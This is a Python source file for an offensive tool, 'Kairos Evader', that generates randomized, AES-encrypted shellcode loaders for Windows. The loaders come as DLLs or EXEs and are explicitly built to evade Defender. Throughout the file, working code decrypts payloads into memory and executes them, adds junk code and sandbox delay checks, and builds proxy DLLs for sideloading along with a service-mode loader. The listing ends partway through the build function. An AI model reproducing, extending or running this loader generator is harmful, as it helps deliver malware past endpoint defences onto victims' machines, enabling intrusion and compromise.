#!/usr/bin/env python3
"""
Kairos Evader - Hardened AES-256 Encrypted Shellcode Loader
Author: Tyler Ramsbey
https://kairos-sec.com
Generates randomized loaders as DLL or EXE with Defender evasion. Raw shellcode
or Windows PE files (EXE/DLL/.NET assemblies) are accepted; PE inputs are passed
through Donut first and the resulting shellcode is AES-256 encrypted like any
other payload.
Usage:
    python3 kairos_evader.py --payload payload.bin --dll comctl32.dll
    python3 kairos_evader.py --payload payload.bin --dll comctl32.dll --proxy
    python3 kairos_evader.py --payload payload.bin --exe updater.exe
    python3 kairos_evader.py --payload payload.bin --exe updater.exe --delay 10
    python3 kairos_evader.py --payload Program.exe --exe updater.exe
    python3 kairos_evader.py --payload Program.exe --exe updater.exe --donut-args '-p "arg1 arg2"'
    python3 kairos_evader.py --payload Program.exe --exe Program.exe --service --service-name VulnSvc
"""
import argparse
import gzip
import json
import os
import random
import shlex
import shutil
import string
import struct
import subprocess
import sys
import tempfile
import urllib.request
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

try:
    import pefile
    HAS_PEFILE = True
except ImportError:
    HAS_PEFILE = False

VERSION = "3.1"
AUTHOR  = "Tyler Ramsbey"
TOOL    = "Kairos Evader"

WINBINDEX_API = "https://winbindex.m417z.com/data/by_filename_compressed/{}.json.gz"
MS_SYMBOL_URL = "https://msdl.microsoft.com/download/symbols/{}/{}/{}"


# \u2500\u2500\u2500 Winbindex DLL Download \u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500

def fetch_winbindex_data(dll_name: str) -> dict:
    """Fetch DLL version data from Winbindex API."""
    url = WINBINDEX_API.format(dll_name)
    print(f"  [*] Fetching Winbindex data for {dll_name}...")
    try:
        req = urllib.request.Request(url, headers={"User-Agent": "KairosEvader/3.0"})
        with urllib.request.urlopen(req, timeout=30) as resp:
            compressed = resp.read()
            decompressed = gzip.decompress(compressed)
            return json.loads(decompressed)
    except Exception as e:
        print(f"  [!] Failed to fetch Winbindex data: {e}")
        return None


def find_latest_x64(data: dict) -> dict:
    """Find the latest x64 version from Winbindex data."""
    candidates = []
    for file_hash, info in data.items():
        if not isinstance(info, dict):
            continue
        file_info = info.get("fileInfo", {})
        machine_type = file_info.get("machineType", 0)
        if machine_type == 0x8664 or machine_type == 34404:
            timestamp = file_info.get("timestamp", 0)
            virtual_size = file_info.get("virtualSize", 0)
            candidates.append({
                "hash": file_hash,
                "timestamp": timestamp,
                "virtual_size": virtual_size,
                "info": info
            })
    if not candidates:
        return None
    candidates.sort(key=lambda x: x["timestamp"], reverse=True)
    return candidates[0]


def build_download_url(dll_name: str, entry: dict) -> str:
    """Build the Microsoft symbol server download URL."""
    file_info = entry["info"].get("fileInfo", {})
    timestamp = file_info.get("timestamp", 0)
    virtual_size = file_info.get("virtualSize", 0)
    time_hex = format(timestamp, 'X')
    size_hex = format(virtual_size, 'x')
    folder = f"{time_hex}{size_hex}"
    return MS_SYMBOL_URL.format(dll_name, folder, dll_name)


def download_dll(dll_name: str, output_path: str) -> bool:
    """Download a DLL from Microsoft via Winbindex."""
    data = fetch_winbindex_data(dll_name)
    if not data:
        return False
    entry = find_latest_x64(data)
    if not entry:
        print(f"  [!] No x64 version found for {dll_name}")
        return False
    url = build_download_url(dll_name, entry)
    print(f"  [*] Downloading from Microsoft Symbol Server...")
    print(f"  [*] URL: {url}")
    try:
        req = urllib.request.Request(url, headers={"User-Agent": "KairosEvader/3.0"})
        with urllib.request.urlopen(req, timeout=60) as resp:
            dll_data = resp.read()
        with open(output_path, "wb") as f:
            f.write(dll_data)
        file_size = os.path.getsize(output_path)
        print(f"  [+] Downloaded {dll_name} ({file_size:,} bytes)")
        return True
    except Exception as e:
        print(f"  [!] Download failed: {e}")
        return False


# \u2500\u2500\u2500 DLL Export Proxying \u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500

def get_dll_exports(dll_path: str) -> list:
    """Extract named exports from a DLL using pefile."""
    if not HAS_PEFILE:
        print("  [!] pefile not installed. Install with: pip install pefile")
        sys.exit(1)
    pe = pefile.PE(dll_path)
    if not hasattr(pe, 'DIRECTORY_ENTRY_EXPORT'):
        print(f"  [!] No exports found in {dll_path}")
        return []
    exports = []
    for exp in pe.DIRECTORY_ENTRY_EXPORT.symbols:
        if exp.name:
            exports.append(exp.name.decode())
    return exports


def generate_proxy_c(exports: list, forward_name: str) -> str:
    """Generate C source for proxy \u2014 loads real DLL and resolves function pointers."""
    lines = []
    lines.append(f"__attribute__((used)) FARPROC fpTable[{len(exports)}] = {{0}};")
    lines.append(f"HMODULE hRealDll = NULL;")
    lines.append("")
    lines.append("void loadRealDll() {")
    lines.append(f"    if (hRealDll) return;")
    lines.append(f'    char p[MAX_PATH];')
    lines.append(f'    GetSystemDirectoryA(p, MAX_PATH);')
    lines.append(f'    strcat(p, "\\\\{forward_name}.dll");')
    lines.append(f'    hRealDll = LoadLibraryA(p);')
    lines.append(f'    if (!hRealDll) return;')
    for i, name in enumerate(exports):
        lines.append(f'    fpTable[{i}] = GetProcAddress(hRealDll, "{name}");')
    lines.append("}")
    return "\n".join(lines)


def generate_proxy_asm(exports: list) -> str:
    """Generate assembly trampolines that jump to real functions."""
    lines = []
    lines.append("    .text")
    lines.append("")
    lines.append("    .extern fpTable")
    lines.append("")
    for i, name in enumerate(exports):
        offset = i * 8
        lines.append(f"    .global {name}")
        lines.append(f"    .def {name}; .scl 2; .type 32; .endef")
        lines.append(f"{name}:")
        lines.append(f"    lea fpTable(%rip), %rax")
        lines.append(f"    mov {offset}(%rax), %rax")
        lines.append(f"    jmp *%rax")
        lines.append("")
    return "\n".join(lines)


# \u2500\u2500\u2500 Randomization Helpers \u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500

def rand_name(length=None):
    """Generate a random C-safe identifier."""
    if length is None:
        length = random.randint(6, 14)
    first = random.choice(string.ascii_letters + "_")
    rest = ''.join(random.choices(string.ascii_letters + string.digits + "_", k=length - 1))
    return first + rest


def rand_int():
    """Generate a random integer for junk operations."""
    return random.randint(1, 50000)


def generate_junk_lines(count=None):
    """Generate random junk code lines that compile but do nothing meaningful."""
    if count is None:
        count = random.randint(2, 6)
    lines = []
    for _ in range(count):
        choice = random.randint(0, 7)
        v = rand_name(8)
        if choice == 0:
            lines.append(f"    int {v} = {rand_int()} + {rand_int()}; (void){v};")
        elif choice == 1:
            lines.append(f"    volatile int {v} = {rand_int()} ^ {rand_int()};")
        elif choice == 2:
            lines.append(f"    char {v}[] = \"{rand_name(random.randint(3, 8))}\"; (void){v};")
        elif choice == 3:
            lines.append(f"    if ({rand_int()} > {rand_int() + 50001}) {{ volatile int {v} = {rand_int()}; }}")
        elif choice == 4:
            lines.append(f"    volatile DWORD {v} = GetTickCount() + {rand_int()};")
        elif choice == 5:
            lines.append(f"    for (int {v} = 0; {v} < {random.randint(1, 3)}; {v}++) {{ volatile int {rand_name(6)} = {rand_int()}; }}")
        elif choice == 6:
            lines.append(f"    volatile unsigned long {v} = (unsigned long)({rand_int()} * {random.randint(1, 100)});")
        elif choice == 7:
            lines.append(f"    DWORD {v} = 0; {v} += {rand_int()}; (void){v};")
    return "\n".join(lines)


def generate_junk_functions(count=None):
    """Generate complete junk functions that never get called meaningfully."""
    if count is None:
        count = random.randint(2, 5)
    functions = []
    for _ in range(count):
        fname = rand_name(10)
        ret_type = random.choice(["int", "DWORD", "void"])
        body = generate_junk_lines(random.randint(2, 5))
        if ret_type == "void":
            ret_stmt = ""
        elif ret_type == "int":
            ret_stmt = f"\n    return {rand_int()};"
        else:
            ret_stmt = f"\n    return (DWORD){rand_int()};"
        func = f"""
{ret_type} {fname}() {{
{body}{ret_stmt}
}}
"""
        functions.append(func)
    return "\n".join(functions)


# \u2500\u2500\u2500 C Source Generation \u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500

def generate_source(key: bytes, iv: bytes, fmt: str, delay: int, proxy_c: str = "",
                    service: bool = False, service_name: str = "KairosService",
                    console: bool = False) -> str:
    """Generate a randomized C loader source."""
    fn_decrypt   = rand_name(12)
    var_enc_size = rand_name(10)
    var_alg      = rand_name(10)
    var_key_h    = rand_name(10)
    var_plain    = rand_name(10)
    var_tmp_iv   = rand_name(10)
    var_cb_plain = rand_name(10)
    var_old_prot = rand_name(10)
    var_key_arr  = rand_name(10)
    var_iv_arr   = rand_name(10)
    key_hex = ", ".join(f"0x{b:02x}" for b in key)
    iv_hex  = ", ".join(f"0x{b:02x}" for b in iv)
    if delay > 0:
        delay_ms = delay * 1000
        delay_var = rand_name(8)
        delay_code = f"""
    // Timing check
    DWORD {delay_var} = GetTickCount();
    Sleep({delay_ms});
    if (GetTickCount() - {delay_var} < {delay_ms - 500}) return;
"""
    else:
        delay_code = ""
    junk_funcs = generate_junk_functions()
    service_include = "#include <winsvc.h>" if service else ""
    source = f"""
#include <windows.h>
{service_include}
#include <bcrypt.h>
#include <string.h>
#pragma comment(lib, "bcrypt.lib")
extern unsigned char _binary_payload_enc_start[];
extern unsigned char _binary_payload_enc_end[];
unsigned char {var_key_arr}[] = {{ {key_hex} }};
unsigned char {var_iv_arr}[]  = {{ {iv_hex} }};
{proxy_c}
{junk_funcs}
void {fn_decrypt}() {{
{delay_code}
{generate_junk_lines()}
    DWORD {var_enc_size} = (DWORD)(_binary_payload_enc_end - _binary_payload_enc_start);
    BCRYPT_ALG_HANDLE {var_alg} = NULL;
    BCRYPT_KEY_HANDLE {var_key_h} = NULL;
    ULONG {var_cb_plain} = 0;
{generate_junk_lines()}
    BCryptOpenAlgorithmProvider(&{var_alg}, BCRYPT_AES_ALGORITHM, NULL, 0);
    BCryptSetProperty({var_alg}, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_CBC,
                      sizeof(BCRYPT_CHAIN_MODE_CBC), 0);
    BCryptGenerateSymmetricKey({var_alg}, &{var_key_h}, NULL, 0, {var_key_arr}, sizeof({var_key_arr}), 0);
    unsigned char* {var_plain} = (unsigned char*)VirtualAlloc(
        NULL, {var_enc_size}, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE
    );
    if (!{var_plain}) {{
        BCryptDestroyKey({var_key_h});
        BCryptCloseAlgorithmProvider({var_alg}, 0);
        return;
    }}
{generate_junk_lines()}
    UCHAR {var_tmp_iv}[16];
    memcpy({var_tmp_iv}, {var_iv_arr}, 16);
    BCryptDecrypt({var_key_h}, _binary_payload_enc_start, {var_enc_size}, NULL,
                  {var_tmp_iv}, sizeof({var_tmp_iv}), {var_plain}, {var_enc_size}, &{var_cb_plain},
                  BCRYPT_BLOCK_PADDING);
    DWORD {var_old_prot};
    VirtualProtect({var_plain}, {var_cb_plain}, PAGE_EXECUTE_READ, &{var_old_prot});
    ((void(*)()){var_plain})();
    BCryptDestroyKey({var_key_h});
    BCryptCloseAlgorithmProvider({var_alg}, 0);
}}
"""
    if fmt == "dll":
        var_thread = rand_name(10)
        # If proxying, call loadRealDll in DllMain before anything else
        load_proxy = "        loadRealDll();" if proxy_c else ""
        source += f"""
BOOL WINAPI DllMain(HINSTANCE hDll, DWORD dwReason, LPVOID lpReserved) {{
    if (dwReason == DLL_PROCESS_ATTACH) {{
{load_proxy}
        HANDLE {var_thread} = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE){fn_decrypt}, NULL, 0, NULL);
        if ({var_thread}) CloseHandle({var_thread});
    }}
    return TRUE;
}}
"""
    else:
        var_thread = rand_name(10)
        exe_entry = ("int main(void)" if console else
                     "int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, "
                     "LPSTR lpCmdLine, int nCmdShow)")
        if service:
            var_status_handle = rand_name(10)
            var_status        = rand_name(10)
            var_stop_event    = rand_name(10)
            var_handler       = rand_name(10)
            var_service_main  = rand_name(10)
            var_table         = rand_name(10)
            svc_name = service_name.replace("\\", "\\\\").replace('"', '\\"')
            source += f"""
SERVICE_STATUS_HANDLE {var_status_handle} = NULL;
SERVICE_STATUS {var_status} = {{0}};
HANDLE {var_stop_event} = NULL;

void WINAPI {var_handler}(DWORD dwControl) {{
    if (dwControl == SERVICE_CONTROL_STOP || dwControl == SERVICE_CONTROL_SHUTDOWN) {{
        {var_status}.dwCurrentState = SERVICE_STOP_PENDING;
        SetServiceStatus({var_status_handle}, &{var_status});
        if ({var_stop_event}) SetEvent({var_stop_event});
    }}
}}

void WINAPI {var_service_main}(DWORD argc, LPSTR *argv) {{
    {var_status_handle} = RegisterServiceCtrlHandlerA("{svc_name}", {var_handler});
    if (!{var_status_handle}) return;
    {var_status}.dwServiceType = SERVICE_WIN32_OWN_PROCESS;
    {var_status}.dwControlsAccepted = SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN;
    {var_status}.dwCurrentState = SERVICE_RUNNING;
    SetServiceStatus({var_status_handle}, &{var_status});
    {var_stop_event} = CreateEventA(NULL, TRUE, FALSE, NULL);
    HANDLE {var_thread} = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE){fn_decrypt}, NULL, 0, NULL);
    if ({var_thread}) {{
        WaitForSingleObject({var_thread}, INFINITE);
        CloseHandle({var_thread});
    }}
    {var_status}.dwCurrentState = SERVICE_STOPPED;
    SetServiceStatus({var_status_handle}, &{var_status});
}}

{exe_entry} {{
    SERVICE_TABLE_ENTRYA {var_table}[] = {{
        {{ (LPSTR)"{svc_name}", (LPSERVICE_MAIN_FUNCTIONA){var_service_main} }},
        {{ NULL, NULL }}
    }};
    if (!StartServiceCtrlDispatcherA({var_table})) {{
        // Not launched by the service control manager - run the payload directly
        HANDLE {var_thread} = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE){fn_decrypt}, NULL, 0, NULL);
        if ({var_thread}) {{
            WaitForSingleObject({var_thread}, INFINITE);
            CloseHandle({var_thread});
        }}
    }}
    return 0;
}}
"""
        else:
            source += f"""
{exe_entry} {{
{generate_junk_lines()}
    HANDLE {var_thread} = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE){fn_decrypt}, NULL, 0, NULL);
    if ({var_thread}) {{
        WaitForSingleObject({var_thread}, INFINITE);
        CloseHandle({var_thread});
    }}
    return 0;
}}
"""
    return source


# \u2500\u2500\u2500 PE to Shellcode (Donut) \u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500

def is_pe_payload(payload_path: str) -> bool:
    """Return True if the file has a valid DOS/PE header (EXE, DLL, .NET assembly)."""
    try:
        with open(payload_path, "rb") as f:
            head = f.read(0x40)
            if len(head) < 0x40 or head[:2] != b"MZ":
                return False
            e_lfanew = struct.unpack_from("<I", head, 0x3C)[0]
            f.seek(e_lfanew)
            return f.read(4) == b"PE\0\0"
    except OSError:
        return False


def find_donut(explicit_path: str = None):
    """Locate the Donut generator.

    Returns (backend, location) where backend is "cli", "module" or None.
    The CLI generator is preferred; the donut-shellcode Python module is used
    as a fallback when no binary is available.
    """
    if explicit_path:
        if not os.path.isfile(explicit_path):
            print(f"  [!] Donut generator not found: {explicit_path}")
            sys.exit(1)
        return "cli", explicit_path

    for candidate in ("donut", "donut.exe"):
        found = shutil.which(candidate)
        if found:
            return "cli", found

    try:
        import donut  # noqa: F401
        return "module", None
    except ImportError:
        return None, None


def pe_subsystem(pe_path: str):
    """Return the PE subsystem value (2=GUI, 3=console) or None."""
    if HAS_PEFILE:
        try:
            pe = pefile.PE(pe_path, fast_load=True)
            subsystem = pe.OPTIONAL_HEADER.Subsystem
            pe.close()
            return subsystem
        except Exception:
            pass
    try:
        with open(pe_path, "rb") as f:
            head = f.read(0x40)
            e_lfanew = struct.unpack_from("<I", head, 0x3C)[0]
            f.seek(e_lfanew + 24 + 68)
            return struct.unpack("<H", f.read(2))[0]
    except (OSError, struct.error):
        return None


def detect_pe_arch(pe_path: str):
    """Best-effort architecture detection for a PE input (x86 or x64)."""
    if not HAS_PEFILE:
        return None
    try:
        pe = pefile.PE(pe_path)
        machine = pe.FILE_HEADER.Machine
        arch = None
        if machine == 0x8664:
            arch = "x64"
        elif machine == 0x14c:
            arch = "x86"
            # IL-only assemblies default to x64 unless they require a 32-bit host
            clr = pe.OPTIONAL_HEADER.DATA_DIRECTORY[
                pefile.DIRECTORY_ENTRY["IMAGE_DIRECTORY_ENTRY_COM_DESCRIPTOR"]]
            if clr.VirtualAddress:
                off = pe.get_offset_from_rva(clr.VirtualAddress)
                flags = struct.unpack_from("<I", pe.__data__, off + 16)[0]
                if flags & 0x1 and not flags & 0x2:
                    arch = "x64"
        pe.close()
        return arch
    except Exception:
        return None


# Donut CLI switches mapped to the keyword arguments accepted by the
# donut-shellcode Python module. None means the value is managed by Kairos
# Evader (input/output/format) and is ignored.
_DONUT_OPT_MAP = {
    "a": "arch", "arch": "arch",
    "b": "bypass", "bypass": "bypass",
    "k": "headers", "headers": "headers",
    "c": "cls", "class": "cls",
    "d": "appdomain", "domain": "appdomain",
    "e": "entropy", "entropy": "entropy",
    "f": None, "format": None,
    "i": None, "input": None, "file": None,
    "j": "decoy", "decoy": "decoy",
    "m": "method", "method": "method", "function": "method",
    "n": "modname", "modname": "modname",
    "o": None, "output": None,
    "p": "params", "params": "params", "args": "params",
    "r": "runtime", "runtime": "runtime",
    "s": "server", "server": "server",
    "t": "thread", "thread": "thread",
    "w": "unicode", "unicode": "unicode",
    "x": "exit_opt", "exit": "exit_opt",
    "y": "oep", "fork": "oep", "oep": "oep",
    "z": "compress", "compress": "compress",
}
_DONUT_INT_OPTS = {"arch", "bypass", "headers", "compress", "entropy", "exit_opt",
                   "thread", "unicode"}
_DONUT_FLAG_OPTS = {"thread", "unicode"}


def parse_donut_args(extra_args: str) -> dict:
    """Translate a Donut command line into donut-shellcode module keywords.

    Accepts the same forms as the Donut CLI: -p value, -pvalue, --params value,
    --params=value and --params:value.
    """
    opts = {}
    tokens = shlex.split(extra_args)
    i = 0
    while i < len(tokens):
        token = tokens[i]
        if not token.startswith("-") or token in ("-", "--"):
            raise ValueError(f"unexpected argument {token!r}")
        long_form = token.startswith("--")
        body = token[2:] if long_form else token[1:]
        inline = None
        if long_form:
            for sep in (":", "="):
                if sep in body:
                    body, inline = body.split(sep, 1)
                    break
        else:
            inline = body[1:] or None
            body = body[:1]
        if not body or body not in _DONUT_OPT_MAP:
            raise ValueError(f"unknown or unsupported Donut option {token!r}")
        key = _DONUT_OPT_MAP[body]
        takes_value = key is not None and key not in _DONUT_FLAG_OPTS
        if takes_value:
            if inline is None:
                i += 1
                if i >= len(tokens):
                    raise ValueError(f"Donut option {token!r} requires a value")
                inline = tokens[i]
            if key in _DONUT_INT_OPTS:
                try:
                    inline = int(inline, 0)
                except ValueError:
                    raise ValueError(
                        f"Donut option {token!r} expects a number, got {inline!r}")
            opts[key] = inline
        elif key is not None:
            if inline:
                raise ValueError(f"Donut option {token!r} does not take a value")
            opts[key] = 1
        else:
            # -i/-o/-f are controlled by Kairos Evader; consume but ignore them
            if inline is None and i + 1 < len(tokens):
                i += 1
        i += 1
    return opts


def pe_to_shellcode(pe_path: str, donut_bin: str = None, arch: str = "x64",
                    extra_args: str = "") -> bytes:
    """Convert a Windows PE (EXE/DLL/.NET assembly) into raw Donut shellcode."""
    backend, donut_path = find_donut(donut_bin)
    if not backend:
        print("  [!] Donut was not found \u2014 required to convert EXE/DLL payloads")
        print("      Install with: pip install donut-shellcode")
        print("      Or build from source: git clone https://github.com/TheWover/donut && cd donut && make")
        print("      Then pass --donut /path/to/donut")
        sys.exit(1)

    arch_code = {"x86": 1, "x64": 2, "both": 3}[arch]
    print(f"  [*] Converting {os.path.basename(pe_path)} to shellcode with Donut (arch={arch})...")

    if backend == "cli":
        with tempfile.TemporaryDirectory() as tmpdir:
            out_path = os.path.join(tmpdir, "donut.bin")
            cmd = [donut_path, "-f", "1", "-a", str(arch_code), "-o", out_path]
            if extra_args:
                cmd.extend(shlex.split(extra_args))
            cmd.append(os.path.abspath(pe_path))
            result = subprocess.run(cmd, capture_output=True, text=True)
            if result.returncode != 0 or not os.path.isfile(out_path):
                print(f"  [!] Donut failed (exit {result.returncode}):")
                output = (result.stdout + result.stderr).strip()
                if output:
                    print("\n".join(f"      {line}" for line in output.splitlines()))
                sys.exit(1)
            with open(out_path, "rb") as f:
                shellcode = f.read()
    else:
        import donut
        module_opts = {}
        if extra_args:
            try:
                module_opts = parse_donut_args(extra_args)
            except ValueError as e:
                print(f"  [!] Invalid --donut-args: {e}")
                sys.exit(1)
            if "arch" in module_opts:
                module_opts.pop("arch")
                print("  [!] Ignoring architecture in --donut-args \u2014 use --donut-arch")
        try:
            shellcode = donut.create(file=os.path.abspath(pe_path), arch=arch_code,
                                     **module_opts)
        except Exception as e:
            print(f"  [!] Donut module failed: {e}")
            sys.exit(1)

    if not shellcode:
        print("  [!] Donut returned an empty shellcode blob")
        sys.exit(1)

    print(f"  [+] Donut shellcode: {len(shellcode):,} bytes")
    return bytes(shellcode)


def load_payload(payload_path: str, donut_bin: str = None, donut_arch: str = "x64",
                 donut_args: str = "") -> bytes:
    """Read raw shellcode, or convert a PE input into shellcode first."""
    if is_pe_payload(payload_path):
        print(f"  [*] PE payload detected: {os.path.basename(payload_path)}")
        return pe_to_shellcode(payload_path, donut_bin, donut_arch, donut_args)
    with open(payload_path, "rb") as f:
        return f.read()


# \u2500\u2500\u2500 Build Logic \u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500

def check_tools(arch: str = "x64"):
    """Verify the mingw toolchain for the loader architecture is available."""
    prefix = "i686-w64-mingw32" if arch == "x86" else "x86_64-w64-mingw32"
    tools = {
        f"{prefix}-gcc":     "compiler",
        f"{prefix}-objcopy": "objcopy",
    }
    for tool, label in tools.items():
        if subprocess.run(["which", tool], capture_output=True).returncode != 0:
            print(f"  [!] {label} not found: {tool}")
            print("      Install with: sudo apt install mingw-w64")
            sys.exit(1)


def encrypt_payload(shellcode: bytes) -> tuple:
    """AES-256-CBC encrypt raw shellcode. Returns (encrypted, key, iv)."""
    key = os.urandom(32)
    iv  = os.urandom(16)
    cipher = AES.new(key, AES.MODE_CBC, iv)
    encrypted = cipher.encrypt(pad(shellcode, AES.block_size))
    print(f"  [*] Shellcode size: {len(shellcode):,} bytes")
    print(f"  [*] Encrypted size: {len(encrypted):,} bytes")
    print(f"  [*] AES-256 Key:    {key.hex()}")
    print(f"  [*] IV:             {iv.hex()}")
    return encrypted, key, iv


def build(payload_path: str, output_path: str, fmt: str, delay: int, proxy: bool,
          service: bool = False, service_name: str = "KairosService",
          donut_bin: str = None, donut_arch: str = "x64", donut_args: str = "",
          console: bool = None):
    """Encrypt payload and compile into the specified format."""
    loader_arch = "x86" if donut_arch == "x86" else "x64"
    if loader_arch == "x86":
        compiler = "i686-w64-mingw32-gcc"
        objcopy  = "i686-w64-mingw32-objcopy"
        obj_format = "pe-i386"
        obj_bfd_arch = "i386"
    else:
        compiler = "x86_64-w64-mingw32-gcc"
        objcopy  = "x86_64-w64-mingw32-objcopy"
        obj_format = "pe-x86-64"
        obj_bfd_arch = "i386:x86-64"

    if console is None:
        # Keep console payloads attached to a console so their output and
        # errors are visible; raw shellcode stays silent by default.
        console = (fmt == "exe" and is_pe_payload(payload_path)
                   and pe_subsystem(payload_path) == 3)
    elif fmt != "exe":
        console = False

    # \u2500\u2500\u2500 Handle DLL proxying \u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500
    proxy_c = ""
    proxy_asm = ""
    proxy_dll_name = None
    proxy_enabled = False

    if proxy and fmt == "dll" and loader_arch == "x86":
        print("  [!] --proxy currently generates x64 trampolines only")
        sys.exit(1)

    if proxy and fmt == "dll":
        dll_name = os.path.basename(output_path)
        proxy_dll_name = os.path.splitext(dll_name)[0]
        orig_dll_path = os.path.join(os.getcwd(), proxy_dll_name + "_orig.dll")

        if os.path.isfile(orig_dll_path):
            print(f"  [*] Using existing {proxy_dll_name}_orig.dll for proxy exports")
        else:
            print(f"  [*] Downloading real {dll_name} from Microsoft...")
            if not download_dll(dll_name, orig_dll_path):
                print(f"  [!] Could not download {dll_name}")
                print(f"  [!] Manually place the real DLL at: {orig_dll_path}")
                sys.exit(1)

        exports = get_dll_exports(orig_dll_path)
        if not exports:
            print("  [!] No exports found \u2014 proxy will not work")
            sys.exit(1)

        print(f"  [+] Found {len(exports)} named exports to proxy")
        print(f"  [*] Generating proxy C source and ASM trampolines...")
        proxy_c = generate_proxy_c(exports, proxy_dll_name)
        proxy_asm = generate_proxy_asm(exports)
        proxy_enabled = True

    elif proxy and fmt == "exe":
        print("  [!] --proxy is only supported with --dll, ignoring")

    # \u2500\u2500\u2500 Encrypt and build \u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500
    shellcode = load_payload(payload_path, donut_bin, donut_arch, donut_args)
    encrypted, key, iv = encrypt_payload(shellcode)
    source = generate_source(key, iv, fmt, delay, proxy_c, service, service_name,
                             console)

    with tempfile.TemporaryDirectory() as tmpdir:
        enc_path = os.path.join(tmpdir, "payload.enc")
        obj_path = os.path.join(tmpdir, "payload_enc.o")
        c_path   = os.path.join(tmpdir, "loader.c")
        asm_path = os.path.join(tmpdir, "trampolines.S")

        with open(enc_path, "wb") as f:
            f.write(encrypted)

        print("  [*] Converting encrypted payload to object file...")
        objcopy_cmd = [objcopy, "-I", "binary", "-O", obj_format, "-B", obj_bfd_arch]
        if loader_arch == "x86":
            # i686 COFF underscores C symbols; align objcopy's labels with them
            objcopy_cmd += [
                "--redefine-sym", "_binary_payload_enc_start=__binary_payload_enc_start",
                "--redefine-sym", "_binary_payload_enc_end=__binary_payload_enc_end",
            ]
        objcopy_cmd += ["--rename-section", ".data=.rdata", "payload.enc", obj_path]
        result = subprocess.run(objcopy_cmd, cwd=tmpdir, capture_output=True, text=True)

        if result.returncode != 0:
            print(f"  [!] objcopy failed:\n{result.stderr}")
            sys.exit(1)

        with open(c_path, "w") as f:
            f.write(source)

        output_full = os.path.join(os.getcwd(), output_path)
        print(f"  [*] Compiling {output_path} ({fmt.upper()})...")

        compile_cmd = [compiler, "-O2"]

        if fmt == "dll":
            compile_cmd += ["-shared"]

        compile_cmd += [
            "-mconsole" if console else "-mwindows",
            "-o", output_full,
            c_path,
            obj_path,
        ]

        # Add ASM trampolines if proxying
        if proxy_enabled:
            with open(asm_path, "w") as f:
                f.write(proxy_asm)
            compile_cmd.append(asm_path)

        compile_cmd.append("-lbcrypt")
        if service:
            compile_cmd.append("-ladvapi32")

        result = subprocess.run(compile_cmd, capture_output=True, text=True)

        if result.returncode != 0:
            print(f"  [!] Compilation failed:\n{result.stderr}")
            sys.exit(1)

    file_size = os.path.getsize(output_path)
    print()
    print(f"  [+] Success! Built {output_path} ({file_size:,} bytes)")
    print(f"  [+] Format: {fmt.upper()}")
    print(f"  [+] Architecture: {'x86 (32-bit)' if loader_arch == 'x86' else 'x64'}")
    if fmt == "exe":
        print(f"  [+] Subsystem: {'console' if console else 'windows (no console)'}")
    if delay > 0:
        print(f"  [+] Sandbox delay: {delay}s")
    if proxy_enabled:
        print(f"  [+] Proxy mode: runtime forwarding to System32\\{proxy_dll_name}.dll")
